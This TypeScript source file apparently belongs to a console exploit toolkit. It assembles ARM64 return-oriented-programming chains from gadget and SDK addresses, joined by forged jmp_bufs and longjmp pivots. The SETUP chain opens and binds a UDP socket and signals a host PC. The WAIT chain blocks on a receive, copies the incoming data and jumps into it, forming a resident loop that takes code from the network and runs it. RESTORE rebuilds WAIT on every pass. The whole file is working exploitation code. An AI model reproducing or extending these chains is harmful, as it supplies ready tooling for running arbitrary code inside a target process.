/**
 * The frozen resident protocol-2 console image: SETUP (runs once) + WAIT
 * (re-entered every request) + RESTORE (re-copies WAIT from a pristine
 * template every pass), and the four jmp_bufs that chain them together.
 *
 * WAIT is entered via `longjmp(JWAIT_CHAIN)` with sp at `WAIT_CHAIN_OFF`,
 * the LOWEST resident chain — the chain that makes deep calls sits lowest,
 * with headroom under it — because it alone makes the deep
 * blocking `Recv` call every request; `declareResidentImageArena` (this
 * package) is what turns that placement rule into a checked invariant
 * instead of a comment.
 */

import {
  MAIN_G_BLR_X8,
  MAIN_G_BR_X6,
  MAIN_G_ENTRY,
  MAIN_G_LDP_X0_X1,
  MAIN_G_LDR_X0_W1_SP,
  MAIN_G_LDR_X0_X19_38,
  MAIN_G_LDR_X8_SP8,
  MAIN_G_SIDEEFFECT_X8,
  MAIN_G_STORE_X0_X19,
  MAIN_LONGJMP_PLT,
  MAIN_SOCKET_PLT,
  SDK_BIND_VA,
  SDK_MEMCPY_VA,
  SDK_MULTIPOP_VA,
  SDK_RECV_VA,
  SDK_SENDTO_VA,
} from '../violet/index.ts';
import {
  A_REGION_BYTES,
  B_REGION_OFF,
  FD_SLOT_OFF,
  IMAGE_BASE_OFF,
  IMAGE_END_OFF,
  IMAGE_LEN,
  JB_OFF,
  JENTRY_OFF,
  JWAIT_CHAIN_OFF,
  JWAIT_OFF,
  LISTEN_SA_OFF,
  LPUP_BYTES,
  LPUP_OFF,
  PC_SA_OFF,
  REQUEST_OFFSET,
  RESTORE_CHAIN_OFF,
  RESTORE_CHAIN_WORDS,
  SERVE_RECV_LEN,
  SETUP_CHAIN_OFF,
  SETUP_CHAIN_WORDS,
  STAGING_OFF,
  WAIT_CHAIN_OFF,
  WAIT_CHAIN_WORDS,
  WAIT_TEMPLATE_OFF,
  crc32,
} from '../serve/index.ts';
import { Base, Chain } from '../rop/index.ts';
import { sockaddrIn } from './bootstrap.ts';
import { buildPthreadJmpbuf } from './pthread.ts';
import { declareResidentImageArena } from './resident-image-arena.ts';

/** `b"LPUP"`: the worker's one startup marker. No per-iteration marker is
 * sent: a stray datagram on the response path desyncs the host. */
export const LOOP_SERVE_LPUP = new TextEncoder().encode('LPUP');

export interface BuildServeSetupChainOptions {
  readonly fdSlotAddr: bigint;
  readonly listenSaAddr: bigint;
  readonly pcSaAddr: bigint;
  readonly lpupAddr: bigint;
  readonly jrestoreAddr: bigint;
  readonly lpupLen?: number;
}

/**
 * SETUP (50 words): Socket -> Bind(0.0.0.0:loop_port) -> SendTo(LPUP) ->
 * longjmp(jrestoreAddr, 1). Runs once, entered via `longjmp(Jentry)` with
 * `pc = mainBase + MAIN_G_ENTRY`, `sp = this chain's own address` (set by
 * `buildPthreadJmpbuf`). The only hot-path use of the side-effecting
 * `MAIN_G_SIDEEFFECT_X8` loader in the whole image is here, once.
 */
export function buildServeSetupChain(mainBase: bigint, sdkBase: bigint, options: BuildServeSetupChainOptions): Chain {
  const lpupLen = options.lpupLen ?? LOOP_SERVE_LPUP.length;
  const main = new Base('main', mainBase);
  const fdMinus = options.fdSlotAddr - 0x38n;
  const multipop = sdkBase + BigInt(SDK_MULTIPOP_VA);
  const bindAddr = sdkBase + BigInt(SDK_BIND_VA);
  const sendtoAddr = sdkBase + BigInt(SDK_SENDTO_VA);
  const chain = new Chain();

  chain.emit([main.at(MAIN_G_LDR_X0_W1_SP), 0n, 0n, options.fdSlotAddr], [
    'setup entry 0x396c40 next (0xe0e14)', 'setup x2=0', 'setup x20=0', 'setup x19=fd_slot',
  ]);
  chain.emit([2n, 2n, 0n, main.at(MAIN_G_SIDEEFFECT_X8)], [
    'setup socket x0=2 (AF_INET)', 'setup socket w1=2 (SOCK_DGRAM)', 'setup socket x29', 'setup socket next (0x1f5804)',
  ]);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_SOCKET_PLT)], ['setup socket 0x1f5804 next (0x147450)', 'setup socket x8=Socket stub']);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), 0n], ['setup socket 0x147450 next (0x1751f0; store fd)', 'setup socket spare']);
  chain.emit([multipop, fdMinus], ['setup store fd next (sdk multipop; Bind)', 'setup store fd new x19=fd_slot-0x38']);
  chain.emit([0n, options.listenSaAddr, 16n, 0n, 0n, 0n, bindAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'setup bind x0 (fd loaded from arena next)', 'setup bind x1=&listen_sa', 'setup bind x2=16',
    'setup bind x3=0', 'setup bind x4=0', 'setup bind x5=0', 'setup bind x6=sdk Bind body',
    'setup bind x7=0', 'setup bind x29=0', 'setup bind next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['setup bind 0x25348c next (br x6)', 'setup bind new x19=fd_slot-0x38']);
  chain.emit([multipop, fdMinus], ['setup bind br-x6 return next (sdk multipop; SendTo LPUP)', 'setup bind br-x6 new x19=fd_slot-0x38']);
  chain.emit([0n, options.lpupAddr, BigInt(lpupLen), 0n, options.pcSaAddr, 16n, sendtoAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'setup lpup x0 (fd loaded from arena next)', 'setup lpup x1=&lpup', 'setup lpup x2=lpup_len',
    'setup lpup x3=0', 'setup lpup x4=&pc_sa', 'setup lpup x5=16', 'setup lpup x6=sdk SendTo body',
    'setup lpup x7=0', 'setup lpup x29=0', 'setup lpup next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['setup lpup 0x25348c next (br x6)', 'setup lpup new x19=fd_slot-0x38']);
  chain.emit([main.at(MAIN_G_LDR_X8_SP8), 0n], ['setup lpup br-x6 return next (0x69699c; x8=longjmp)', 'setup lpup br-x6 new x19=0']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), main.at(MAIN_LONGJMP_PLT)], ['setup x8-loader next (0x28e458)', 'setup x8=main longjmp PLT']);
  chain.emit([options.jrestoreAddr, 1n, main.at(MAIN_G_BLR_X8), 0n], [
    'setup longjmp x0=Jrestore', 'setup longjmp x1=1', 'setup longjmp next (0x147450)', 'setup longjmp x19=0',
  ]);
  chain.emit([0n, 0n], ['setup longjmp 0x147450 next (never returns)', 'setup longjmp spare']);

  chain.assertWordCount(SETUP_CHAIN_WORDS);
  return chain;
}

export interface BuildServeWaitChainOptions {
  readonly fdSlotAddr: bigint;
  readonly stagingAddr: bigint;
  readonly requestAddr: bigint;
  readonly bRegionAddr: bigint;
  readonly jbAddr: bigint;
  readonly recvLen?: number;
  readonly copyLen?: number;
}

/**
 * WAIT (38 words = 304 B): single `Recv(combined)` -> `memcpy` A_PAD ->
 * enter B. Entered via `longjmp(JWAIT_CHAIN)` with `pc = main + MAIN_G_ENTRY`,
 * `sp = WAIT chain base`. No `MAIN_G_SIDEEFFECT_X8` anywhere on this chain
 * — gadget hygiene: never on a per-request/hot chain.
 */
export function buildServeWaitChain(mainBase: bigint, sdkBase: bigint, options: BuildServeWaitChainOptions): Chain {
  const recvLen = options.recvLen ?? SERVE_RECV_LEN;
  const copyLen = options.copyLen ?? A_REGION_BYTES;
  if (copyLen !== A_REGION_BYTES) {
    throw new RangeError(`copyLen must be A_REGION_BYTES (0x${A_REGION_BYTES.toString(16)}), got ${copyLen}`);
  }
  if (options.bRegionAddr !== options.stagingAddr + BigInt(A_REGION_BYTES)) {
    throw new RangeError('bRegionAddr must equal stagingAddr + A_REGION_BYTES');
  }
  const main = new Base('main', mainBase);
  const fdMinus = options.fdSlotAddr - 0x38n;
  const multipop = sdkBase + BigInt(SDK_MULTIPOP_VA);
  const recvAddr = sdkBase + BigInt(SDK_RECV_VA);
  const memcpyAddr = sdkBase + BigInt(SDK_MEMCPY_VA);
  const chain = new Chain();

  chain.emit([multipop, 0n, 0n, fdMinus], [
    'serve wait entry 0x396c40 next (sdk multipop; single Recv)', 'serve wait entry x2=0',
    'serve wait entry x20=0', 'serve wait entry x19=fd_slot-0x38',
  ]);
  chain.emit([0n, options.stagingAddr, BigInt(recvLen), 0n, 0n, 0n, recvAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'serve wait recv x0 (fd loaded from arena next)', 'serve wait recv x1=&STAGING (P+0xBFE00)',
    'serve wait recv x2=recv_len (staging+B max 0x30200)', 'serve wait recv x3=0 (blocking)',
    'serve wait recv x4=0', 'serve wait recv x5=0', 'serve wait recv x6=sdk Recv body',
    'serve wait recv x7=0', 'serve wait recv x29=0', 'serve wait recv next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['serve wait recv 0x25348c next (br x6)', 'serve wait recv new x19=fd_slot-0x38']);
  chain.emit([multipop, fdMinus], ['serve wait recv br-x6 return next (sdk multipop; memcpy A_PAD)', 'serve wait recv br-x6 new x19=fd_slot-0x38']);
  chain.emit([options.requestAddr, options.stagingAddr, BigInt(copyLen), 0n, 0n, 0n, memcpyAddr, 0n, 0n, main.at(MAIN_G_BR_X6)], [
    'serve wait memcpy x0=dst P+0x40000', 'serve wait memcpy x1=src P+STAGING_OFF',
    'serve wait memcpy x2=A_REGION_BYTES 0x200', 'serve wait memcpy x3=0', 'serve wait memcpy x4=0',
    'serve wait memcpy x5=0', 'serve wait memcpy x6=sdk memcpy body (frameless leaf)',
    'serve wait memcpy x7=0', 'serve wait memcpy x29=0', 'serve wait memcpy next (br x6)',
  ]);
  chain.emit([main.at(MAIN_G_LDR_X8_SP8), 0n], ['serve wait memcpy br-x6 return next (0x69699c; x8=longjmp)', 'serve wait memcpy br-x6 new x19=0']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), main.at(MAIN_LONGJMP_PLT)], ['serve wait x8-loader next (0x28e458)', 'serve wait x8=main longjmp PLT']);
  chain.emit([options.jbAddr, 1n, main.at(MAIN_G_BLR_X8), 0n], [
    'serve wait longjmp x0=JB', 'serve wait longjmp x1=1', 'serve wait longjmp next (0x147450)', 'serve wait longjmp x19=0',
  ]);
  chain.emit([0n, 0n], ['serve wait longjmp 0x147450 next (never returns)', 'serve wait longjmp spare']);

  chain.assertWordCount(WAIT_CHAIN_WORDS);
  if (chain.words.includes(main.at(MAIN_G_SIDEEFFECT_X8))) {
    throw new RangeError('serve wait chain must never use MAIN_G_SIDEEFFECT_X8 (hot-path gadget hygiene)');
  }
  return chain;
}

export interface BuildServeRestoreChainOptions {
  readonly waitChainAddr: bigint;
  readonly templateAddr: bigint;
  readonly copyLen: number;
  readonly jwaitChainAddr: bigint;
}

/**
 * RESTORE (26 words): stackless `memcpy(template -> WAIT)` via the frameless
 * sdk leaf (`sdk+SDK_MEMCPY_VA`), then `longjmp` to the WAIT working chain.
 * Entered via `longjmp(JWAIT)` with `pc = main + MAIN_G_ENTRY`,
 * `sp = RESTORE chain base`.
 */
export function buildServeRestoreChain(mainBase: bigint, sdkBase: bigint, options: BuildServeRestoreChainOptions): Chain {
  if (options.copyLen <= 0 || options.copyLen % 8 !== 0 || options.copyLen > 0x10000) {
    throw new RangeError(`copyLen must be a positive multiple of 8 (<= 0x10000), got ${options.copyLen}`);
  }
  const main = new Base('main', mainBase);
  const multipop = sdkBase + BigInt(SDK_MULTIPOP_VA);
  const memcpyAddr = sdkBase + BigInt(SDK_MEMCPY_VA);
  const chain = new Chain();

  chain.emit([main.at(MAIN_G_LDR_X8_SP8), 0n, 0n, 0n], [
    'restore entry 0x396c40 next (0x69699c; x8=memcpy)', 'restore entry x2=0', 'restore entry x20=0', 'restore entry x19=0',
  ]);
  chain.emit([multipop, memcpyAddr], ['restore x8-loader next (sdk multipop; memcpy args)', 'restore x8=sdk memcpy body (stackless leaf)']);
  chain.emit([options.waitChainAddr, options.templateAddr, BigInt(options.copyLen), 0n, 0n, 0n, 0n, 0n, 0n, main.at(MAIN_G_BLR_X8)], [
    'restore memcpy x0=dst (working wait chain)', 'restore memcpy x1=src (pristine template)',
    'restore memcpy x2=copy_len (WAIT chain bytes)', 'restore memcpy x3', 'restore memcpy x4',
    'restore memcpy x5', 'restore memcpy x6', 'restore memcpy x7', 'restore memcpy x29',
    'restore memcpy next (0x147450 call x8)',
  ]);
  chain.emit([main.at(MAIN_G_LDR_X8_SP8), 0n], ['restore memcpy return next (0x69699c; x8=longjmp)', 'restore memcpy return spare']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), main.at(MAIN_LONGJMP_PLT)], ['restore x8-loader next (0x28e458)', 'restore x8=main longjmp PLT']);
  chain.emit([options.jwaitChainAddr, 1n, main.at(MAIN_G_BLR_X8), 0n], [
    'restore longjmp x0=Jwait_chain', 'restore longjmp x1=1', 'restore longjmp next (0x147450)', 'restore longjmp x19=0',
  ]);
  chain.emit([0n, 0n], ['restore longjmp 0x147450 next (never returns)', 'restore longjmp spare']);

  chain.assertWordCount(RESTORE_CHAIN_WORDS);
  if (chain.words.includes(main.at(MAIN_G_SIDEEFFECT_X8))) {
    throw new RangeError('serve restore chain must never use MAIN_G_SIDEEFFECT_X8 (hot-path gadget hygiene)');
  }
  return chain;
}

export interface BuiltServeImage {
  readonly pointer: bigint;
  readonly image: Uint8Array;
  readonly imageBase: bigint;
  readonly imageLen: number;
  readonly imageCrc: number;
  readonly setupWords: readonly bigint[];
  readonly waitWords: readonly bigint[];
  readonly restoreWords: readonly bigint[];
  readonly jentry: Uint8Array;
  readonly jwait: Uint8Array;
  readonly jwaitChain: Uint8Array;
  readonly jb: Uint8Array;
  readonly listenSa: Uint8Array;
  readonly pcSa: Uint8Array;
  readonly fdSlot: bigint;
  readonly loopPort: number;
  readonly replyPort: number;
}

function putImageBytes(image: Uint8Array, absOff: number, data: Uint8Array): void {
  const rel = absOff - IMAGE_BASE_OFF;
  if (rel < 0 || rel + data.length > image.length) {
    throw new RangeError(`serve image data at 0x${absOff.toString(16)} len ${data.length} outside the image`);
  }
  image.set(data, rel);
}

/**
 * Build the complete resident protocol-2 console image for arena `pointer`
 * (the malloc'd `P`). Returns the contiguous image blob poked at
 * `pointer + IMAGE_BASE_OFF` (length `IMAGE_LEN`, CRC-32 `imageCrc`), the
 * three chains, the four jmp_bufs, both sockaddrs, and `fdSlot`.
 *
 * `declareResidentImageArena` (this package) checks the WAIT/SETUP/RESTORE
 * placement invariant; its `verify()` throws before this function returns
 * anything if the geometry is wrong.
 */
export function buildServeImage(
  mainBase: bigint,
  sdkBase: bigint,
  pointer: bigint,
  pcIp: string,
  loopPort: number,
  replyPort: number,
): BuiltServeImage {
  if (pointer <= 0n || pointer % 16n !== 0n) {
    throw new RangeError(`arena pointer must be positive and 16-aligned, got 0x${pointer.toString(16)}`);
  }

  const fdSlot = pointer + BigInt(FD_SLOT_OFF);
  const listenSa = sockaddrIn('0.0.0.0', loopPort);
  const pcSa = sockaddrIn(pcIp, replyPort);
  const entryPc = mainBase + BigInt(MAIN_G_ENTRY);

  const setup = buildServeSetupChain(mainBase, sdkBase, {
    fdSlotAddr: fdSlot,
    listenSaAddr: pointer + BigInt(LISTEN_SA_OFF),
    pcSaAddr: pointer + BigInt(PC_SA_OFF),
    lpupAddr: pointer + BigInt(LPUP_OFF),
    jrestoreAddr: pointer + BigInt(JWAIT_OFF),
  });
  const staging = pointer + BigInt(STAGING_OFF);
  const bRegion = pointer + BigInt(B_REGION_OFF);
  const wait = buildServeWaitChain(mainBase, sdkBase, {
    fdSlotAddr: fdSlot,
    stagingAddr: staging,
    requestAddr: pointer + BigInt(REQUEST_OFFSET),
    bRegionAddr: bRegion,
    jbAddr: pointer + BigInt(JB_OFF),
    recvLen: SERVE_RECV_LEN,
    copyLen: A_REGION_BYTES,
  });
  const restore = buildServeRestoreChain(mainBase, sdkBase, {
    waitChainAddr: pointer + BigInt(WAIT_CHAIN_OFF),
    templateAddr: pointer + BigInt(WAIT_TEMPLATE_OFF),
    copyLen: wait.byteLength,
    jwaitChainAddr: pointer + BigInt(JWAIT_CHAIN_OFF),
  });

  const jentry = buildPthreadJmpbuf(fdSlot, entryPc, pointer + BigInt(SETUP_CHAIN_OFF));
  const jwait = buildPthreadJmpbuf(fdSlot, entryPc, pointer + BigInt(RESTORE_CHAIN_OFF));
  const jwaitChain = buildPthreadJmpbuf(fdSlot, entryPc, pointer + BigInt(WAIT_CHAIN_OFF));
  const jb = buildPthreadJmpbuf(fdSlot, entryPc, pointer + BigInt(B_REGION_OFF));

  const image = new Uint8Array(IMAGE_LEN);
  putImageBytes(image, SETUP_CHAIN_OFF, setup.toBytes());
  putImageBytes(image, RESTORE_CHAIN_OFF, restore.toBytes());
  putImageBytes(image, WAIT_CHAIN_OFF, wait.toBytes());
  putImageBytes(image, WAIT_TEMPLATE_OFF, wait.toBytes());
  putImageBytes(image, JENTRY_OFF, jentry);
  putImageBytes(image, JWAIT_OFF, jwait);
  putImageBytes(image, JWAIT_CHAIN_OFF, jwaitChain);
  putImageBytes(image, JB_OFF, jb);
  putImageBytes(image, LISTEN_SA_OFF, listenSa);
  putImageBytes(image, PC_SA_OFF, pcSa);
  putImageBytes(image, LPUP_OFF, LOOP_SERVE_LPUP.subarray(0, LPUP_BYTES));
  const imageCrc = crc32(image, 0);

  // Arena.verify() rejects the historical SETUP/RESTORE-below-WAIT layout
  // (resident-image-arena.ts); build the image only once it passes.
  declareResidentImageArena(pointer);
  if (IMAGE_BASE_OFF + image.length > IMAGE_END_OFF) {
    throw new RangeError('serve image overruns IMAGE_END_OFF');
  }

  return {
    pointer,
    image,
    imageBase: pointer + BigInt(IMAGE_BASE_OFF),
    imageLen: image.length,
    imageCrc,
    setupWords: setup.words,
    waitWords: wait.words,
    restoreWords: restore.words,
    jentry,
    jwait,
    jwaitChain,
    jb,
    listenSa,
    pcSa,
    fdSlot,
    loopPort,
    replyPort,
  };
}
